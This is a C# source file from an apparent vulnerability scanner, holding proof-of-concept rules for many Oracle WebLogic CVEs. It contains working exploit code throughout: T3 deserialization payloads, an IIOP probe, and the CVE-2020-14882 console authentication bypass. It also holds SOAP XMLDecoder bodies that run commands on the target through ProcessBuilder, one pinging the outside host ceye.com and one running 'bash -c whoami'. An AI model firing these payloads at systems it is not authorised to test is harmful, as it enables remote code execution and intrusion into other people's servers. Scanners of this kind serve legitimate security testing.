using System.Net.Sockets;
using System.Text;
using PlutoxShell.Builtin.Native.Infrastructure;

namespace PlutoxShell.Builtin.Native.Features.Poc;

public static partial class MiddlewareCatalog
{
    private const string T3HandshakeHex = "74332031322e322e310a41533a3235350a484c3a31390a4d533a31303030303030300a0a";
    private const string IiopHex = "47494f50010200030000001700000002000000000000000b4e616d6553657276696365";
    private static readonly IReadOnlyDictionary<string, string> WeblogicXmlHeaders = PocRules.Headers("Content-Type", "text/xml", "Accept-Language", "zh-CN,zh;q=0.9,en;q=0.8", "User-Agent", "Mozilla/5.0 (Macintosh; U; Intel Mac OS X 10_6_8; en-us) AppleWebKit/534.50 (KHTML, like Gecko) Version/5.1 Safari/534.50");

    private static IEnumerable<PocRule> WeblogicRules()
    {
        yield return WeblogicHttp("middleware/weblogic/CVE_2014_4210.py", "CVE_2014_4210(weblogic)", "/uddiexplorer/", response => response.StatusCode == 200,
            "https://github.com/rabbitmask/WeblogicScan/blob/master/poc/CVE_2014_4210.py", "T3 HELO 指纹且 /uddiexplorer/ HTTP 200");

        foreach (var item in new[]
        {
            (Source: "CVE_2016_0638.py", Signature: "weblogic.jms.common.StreamMessageImpl", Regex: false, Payload: MiddlewarePayloads.T3ObjectA),
            (Source: "CVE_2016_3510.py", Signature: "org.apache.commons.collections.functors.InvokerTransformer", Regex: false, Payload: MiddlewarePayloads.T3ObjectA),
            (Source: "CVE_2017_3248.py", Signature: @"\$Proxy[0-9]+", Regex: true, Payload: MiddlewarePayloads.T3ObjectA),
            (Source: "CVE_2018_2628.py", Signature: @"\$Proxy[0-9]+", Regex: true, Payload: MiddlewarePayloads.T3ObjectB),
            (Source: "CVE_2018_2893.py", Signature: "StreamMessageImpl", Regex: false, Payload: MiddlewarePayloads.T3ObjectC),
            (Source: "CVE_2019_2890.py", Signature: @"\$Proxy[0-9]+", Regex: true, Payload: MiddlewarePayloads.T3ObjectB),
        })
        {
            var captured = item;
            yield return PocRules.Rule("middleware/weblogic/" + captured.Source, "middleware", Path.GetFileNameWithoutExtension(captured.Source) + "(weblogic)",
                "https://github.com/rabbitmask/WeblogicScan/blob/master/poc/" + captured.Source, async execution =>
                {
                    var fingerprint = await WeblogicFingerprintAsync(execution).ConfigureAwait(false);
                    if (!fingerprint.Matched) return fingerprint;
                    return await WeblogicT3ObjectAsync(execution, captured.Payload, captured.Signature, captured.Regex).ConfigureAwait(false);
                }).Document("verify", "TCP T3", "T3 handshake + request object + serialized payload", "响应包含 " + captured.Signature);
        }

        yield return WeblogicSoap("middleware/weblogic/CVE_2017_10271.py", "CVE_2017_10271(weblogic)", Weblogic10271Body,
            "https://github.com/rabbitmask/WeblogicScan/blob/master/poc/CVE_2017_10271.py");
        yield return WeblogicSoap("middleware/weblogic/CVE_2017_3506.py", "CVE_2017_3506(weblogic)", Weblogic3506Body,
            "https://github.com/rabbitmask/WeblogicScan/blob/master/poc/CVE_2017_3506.py");

        yield return PocRules.Rule("middleware/weblogic/CVE_2018_2894.py", "middleware", "CVE_2018_2894(weblogic)",
            "https://github.com/rabbitmask/WeblogicScan/blob/master/poc/CVE_2018_2894.py", async execution =>
            {
                var fingerprint = await WeblogicFingerprintAsync(execution).ConfigureAwait(false);
                if (!fingerprint.Matched) return fingerprint;
                var begin = await execution.GetAsync("/ws_utc/begin.do").ConfigureAwait(false);
                if (begin.StatusCode == 200) return PocOutcome.Yes("T3 指纹匹配且 /ws_utc/begin.do 可访问", begin);
                var config = await execution.GetAsync("/ws_utc/config.do").ConfigureAwait(false);
                return PocOutcome.From(config.StatusCode == 200, config.StatusCode == 200 ? "T3 指纹匹配且 /ws_utc/config.do 可访问" : "两个 WS-UTC 路径均不可访问", config);
            }).Document("verify", "TCP+GET", "/ws_utc/begin.do 或 /ws_utc/config.do", "T3 HELO 指纹且任一路径 HTTP 200");

        yield return PocRules.Rule("middleware/weblogic/CVE_2019_2725.py", "middleware", "CVE_2019_2725(weblogic)",
            "https://github.com/rabbitmask/WeblogicScan/blob/master/poc/CVE_2019_2725.py", async execution =>
            {
                var fingerprint = await WeblogicFingerprintAsync(execution).ConfigureAwait(false);
                if (!fingerprint.Matched) return fingerprint;
                var first = await execution.SendAsync("POST", "/wls-wsat/CoordinatorPortType", MiddlewarePayloads.Cve20192725Unit, WeblogicXmlHeaders, "text/xml").ConfigureAwait(false);
                if (first.StatusCode == 200) return PocOutcome.Yes("Weblogic 10.3.6 UnitOfWorkChangeSet 请求返回 HTTP 200", first);
                var second = await execution.SendAsync("POST", "/wls-wsat/CoordinatorPortType", MiddlewarePayloads.Cve20192725Event, WeblogicXmlHeaders, "text/xml").ConfigureAwait(false);
                return PocOutcome.From(second.StatusCode == 200, second.StatusCode == 200 ? "Weblogic 12.1.3 EventData 请求返回 HTTP 200" : "两个反序列化请求均未返回 HTTP 200", second);
            }).Document("verify", "TCP+POST", "/wls-wsat/CoordinatorPortType", "T3 HELO 后 10.3.6 或 12.1.3 静态 SOAP 请求返回 HTTP 200", WeblogicXmlHeaders);

        yield return PocRules.Rule("middleware/weblogic/CVE_2019_2729.py", "middleware", "CVE_2019_2729(weblogic)",
            "https://github.com/rabbitmask/WeblogicScan/blob/master/poc/CVE_2019_2729.py", async execution =>
            {
                var fingerprint = await WeblogicFingerprintAsync(execution).ConfigureAwait(false);
                if (!fingerprint.Matched) return fingerprint;
                var first = await execution.SendAsync("POST", "/wls-wsat/CoordinatorPortType", MiddlewarePayloads.Cve20192729Payload1, WeblogicXmlHeaders, "application/x-www-form-urlencoded").ConfigureAwait(false);
                await Task.Delay(TimeSpan.FromSeconds(1), execution.CancellationToken).ConfigureAwait(false);
                var second = await execution.SendAsync("POST", "/_async/AsyncResponseService", MiddlewarePayloads.Cve20192729Payload2, WeblogicXmlHeaders, "application/x-www-form-urlencoded").ConfigureAwait(false);
                await Task.Delay(TimeSpan.FromSeconds(1), execution.CancellationToken).ConfigureAwait(false);
                var icon = await execution.GetAsync("/_async/favicon.ico").ConfigureAwait(false);
                var matched = first.StatusCode == 200 && first.Text.Contains("uid", StringComparison.Ordinal) || second.StatusCode == 202 && icon.Text.Contains("Vulnerable", StringComparison.Ordinal);
                var outcome = PocOutcome.From(matched, matched ? "异步反序列化响应或 favicon.ico 标记满足成功条件" : "两个反序列化分支均未满足成功条件", first.StatusCode == 200 ? first : icon);
                outcome.Data["async_status"] = second.StatusCode.ToString();
                outcome.Data["favicon_status"] = icon.StatusCode.ToString();
                return outcome;
            }).Document("verify", "TCP+POST+GET", "/wls-wsat/CoordinatorPortType、/_async/AsyncResponseService、/_async/favicon.ico", "第一请求 200 且含 uid，或第二请求 202 且 favicon 含 Vulnerable");

        yield return PocRules.Rule("middleware/weblogic/CVE_2020_14882.py", "middleware", "Weblogic未授权远程命令执行漏洞(CVE-2020-14882&CVE-2020-14883)",
            "http://www.javashuo.com/article/p-glmljccr-oa.html, https://www.cnblogs.com/liliyuanshangcao/p/13962160.html", async execution =>
            {
                var fingerprint = await WeblogicFingerprintAsync(execution).ConfigureAwait(false);
                if (!fingerprint.Matched) return fingerprint;
                const string path = "/console/css/%252e%252e%252fconsole.portal";
                var headers = PocRules.Headers("Content-Type", Form, "User-Agent", "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Safari/537.36");
                var first = await execution.GetAsync(path, headers).ConfigureAwait(false);
                var cookie = first.Header("Set-Cookie");
                if (first.StatusCode != 302 || !cookie.Contains("ADMINCONSOLESESSION", StringComparison.Ordinal)) return PocOutcome.No("未获得 ADMINCONSOLESESSION 302 会话", first);
                var cookiePair = cookie.Split(';', 2)[0];
                var second = await execution.GetAsync(path, PocRules.Headers("Content-Type", Form, "User-Agent", "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Safari/537.36", "Cookie", cookiePair)).ConfigureAwait(false);
                return PocOutcome.From(second.StatusCode == 200, second.StatusCode == 200 ? "携带控制台会话的第二次请求返回 HTTP 200" : "第二次控制台请求未返回 HTTP 200", second);
            }).Document("verify", "TCP+GET+GET", "/console/css/%252e%252e%252fconsole.portal", "首次 302 且含 ADMINCONSOLESESSION，携带 Cookie 第二次 HTTP 200");

        yield return PocRules.Rule("middleware/weblogic/CVE_2020_2551.py", "middleware", "CVE_2020_2551(weblogic)",
            "https://github.com/rockmelodies/CVE-2020-2551", async execution =>
            {
                var fingerprint = await WeblogicFingerprintAsync(execution).ConfigureAwait(false);
                if (!fingerprint.Matched) return fingerprint;
                var port = execution.Port(execution.Target.Scheme == "https" ? 443 : 80);
                var bytes = await PocProtocols.ExchangeAsync(execution, execution.Host, port, Convert.FromHexString(IiopHex), 65536).ConfigureAwait(false);
                var text = Encoding.ASCII.GetString(bytes);
                var matched = text.Contains("GIOP", StringComparison.Ordinal);
                var outcome = await execution.OutcomeAsync(matched, matched ? "T3 指纹匹配且 IIOP NameService 请求返回 GIOP" : "IIOP 响应不含 GIOP", responseText: text).ConfigureAwait(false);
                outcome.Url = $"{execution.Host}:{port}";
                return outcome;
            }).Document("verify", "TCP T3+IIOP", IiopHex, "T3 HELO 指纹且 IIOP 响应包含 GIOP");
    }

    private static PocRule WeblogicHttp(string source, string title, string path, Func<NativeHttpResponse, bool> predicate, string about, string success) =>
        PocRules.Rule(source, "middleware", title, about, async execution =>
        {
            var fingerprint = await WeblogicFingerprintAsync(execution).ConfigureAwait(false);
            if (!fingerprint.Matched) return fingerprint;
            var response = await execution.GetAsync(path).ConfigureAwait(false);
            return PocOutcome.From(predicate(response), predicate(response) ? success : "HTTP 成功条件不满足", response);
        }).Document("verify", "TCP+GET", path, success);

    private static PocRule WeblogicSoap(string source, string title, string body, string about) =>
        PocRules.Rule(source, "middleware", title, about, async execution =>
        {
            var fingerprint = await WeblogicFingerprintAsync(execution).ConfigureAwait(false);
            if (!fingerprint.Matched) return fingerprint;
            var response = await execution.SendAsync("POST", "/wls-wsat/CoordinatorPortType", body, PocRules.Headers("Content-Type", Form), Form).ConfigureAwait(false);
            var fault = execution.Capture(@"<faultstring>.*</faultstring>", response.Text);
            var matched = fault.Contains("<faultstring>java.lang.ProcessBuilder", StringComparison.Ordinal) || fault.Contains("<faultstring>0", StringComparison.Ordinal);
            var outcome = PocOutcome.From(matched, matched ? "SOAP faultstring 表明 ProcessBuilder 已被处理" : "未获得预期 faultstring", response);
            outcome.Data["faultstring"] = fault;
            return outcome;
        }).Document("verify", "TCP+POST", "/wls-wsat/CoordinatorPortType", "T3 HELO 且 faultstring 为 java.lang.ProcessBuilder 或以 0 开头", body: body);

    private static async Task<PocOutcome> WeblogicFingerprintAsync(PocExecution execution)
    {
        var port = execution.Port(execution.Target.Scheme == "https" ? 443 : 80);
        var bytes = await PocProtocols.ExchangeAsync(execution, execution.Host, port, Convert.FromHexString(T3HandshakeHex), 65536).ConfigureAwait(false);
        var text = Encoding.UTF8.GetString(bytes);
        var matched = text.Contains("HELO:", StringComparison.Ordinal);
        var outcome = await execution.OutcomeAsync(matched, matched ? "T3 握手返回 HELO 指纹" : "T3 握手未返回 HELO 指纹", responseText: text).ConfigureAwait(false);
        outcome.Url = $"{execution.Host}:{port}";
        outcome.Data["port"] = port.ToString();
        return outcome;
    }

    private static async Task<PocOutcome> WeblogicT3ObjectAsync(PocExecution execution, string compressedPayload, string signature, bool regex)
    {
        var port = execution.Port(execution.Target.Scheme == "https" ? 443 : 80);
        using var client = await PocProtocols.ConnectAsync(execution, execution.Host, port).ConfigureAwait(false);
        await using var stream = client.GetStream();
        using var timeout = CancellationTokenSource.CreateLinkedTokenSource(execution.CancellationToken);
        timeout.CancelAfter(TimeSpan.FromSeconds(execution.Timeout));
        await stream.WriteAsync(Convert.FromHexString(T3HandshakeHex), timeout.Token).ConfigureAwait(false);
        await Task.Delay(TimeSpan.FromSeconds(1), timeout.Token).ConfigureAwait(false);
        _ = await PocProtocols.ReadOnceAsync(stream, 1024, timeout.Token).ConfigureAwait(false);
        var data2 = PocPayloads.Gunzip(MiddlewarePayloads.T3Data2).Replace("{0}", port.ToString("x4"), StringComparison.Ordinal);
        foreach (var part in new[] { PocPayloads.Gunzip(MiddlewarePayloads.T3Data1), data2, PocPayloads.Gunzip(MiddlewarePayloads.T3Data3), PocPayloads.Gunzip(MiddlewarePayloads.T3Data4) })
            await stream.WriteAsync(Convert.FromHexString(part), timeout.Token).ConfigureAwait(false);
        await Task.Delay(TimeSpan.FromSeconds(2), timeout.Token).ConfigureAwait(false);
        var payload = PocPayloads.Gunzip(MiddlewarePayloads.T3FramePrefix) + PocPayloads.Gunzip(compressedPayload) + PocPayloads.Gunzip(MiddlewarePayloads.T3FrameSuffix);
        payload = (payload.Length / 2 + 4).ToString("x8") + payload;
        await stream.WriteAsync(Convert.FromHexString(payload), timeout.Token).ConfigureAwait(false);
        var response = new StringBuilder();
        for (var count = 0; count < 5; count++)
        {
            try
            {
                var bytes = await PocProtocols.ReadOnceAsync(stream, 4096, timeout.Token).ConfigureAwait(false);
                if (bytes.Length == 0) break;
                response.Append(Encoding.UTF8.GetString(bytes));
                await Task.Delay(100, timeout.Token).ConfigureAwait(false);
            }
            catch (OperationCanceledException) when (!execution.CancellationToken.IsCancellationRequested) { break; }
            catch (IOException) { break; }
        }
        var text = response.ToString();
        var matched = regex ? execution.Match(signature, text) : text.Contains(signature, StringComparison.Ordinal);
        var outcome = await execution.OutcomeAsync(matched, matched ? "T3 反序列化响应包含漏洞签名" : "T3 响应未包含漏洞签名", responseText: text).ConfigureAwait(false);
        outcome.Url = $"{execution.Host}:{port}";
        outcome.Data["port"] = port.ToString();
        outcome.Data["signature"] = signature;
        return outcome;
    }

    private const string Weblogic10271Body = @"<soapenv:Envelope xmlns:soapenv=""http://schemas.xmlsoap.org/soap/envelope/""><soapenv:Header><work:WorkContext xmlns:work=""http://bea.com/2004/06/soap/workarea/""><java><void class=""java.lang.ProcessBuilder""><array class=""java.lang.String"" length=""2""><void index=""0""><string>/usr/sbin/ping</string></void><void index=""1""><string>ceye.com</string></void></array><void method=""start""/></void></java></work:WorkContext></soapenv:Header><soapenv:Body/></soapenv:Envelope>";
    private const string Weblogic3506Body = @"<soapenv:Envelope xmlns:soapenv=""http://schemas.xmlsoap.org/soap/envelope/""><soapenv:Header><work:WorkContext xmlns:work=""http://bea.com/2004/06/soap/workarea/""><java><object class=""java.lang.ProcessBuilder""><array class=""java.lang.String"" length=""3""><void index=""0""><string>/bin/bash</string></void><void index=""1""><string>-c</string></void><void index=""2""><string>whoami</string></void></array><void method=""start""/></object></java></work:WorkContext></soapenv:Header><soapenv:Body/></soapenv:Envelope>";
}
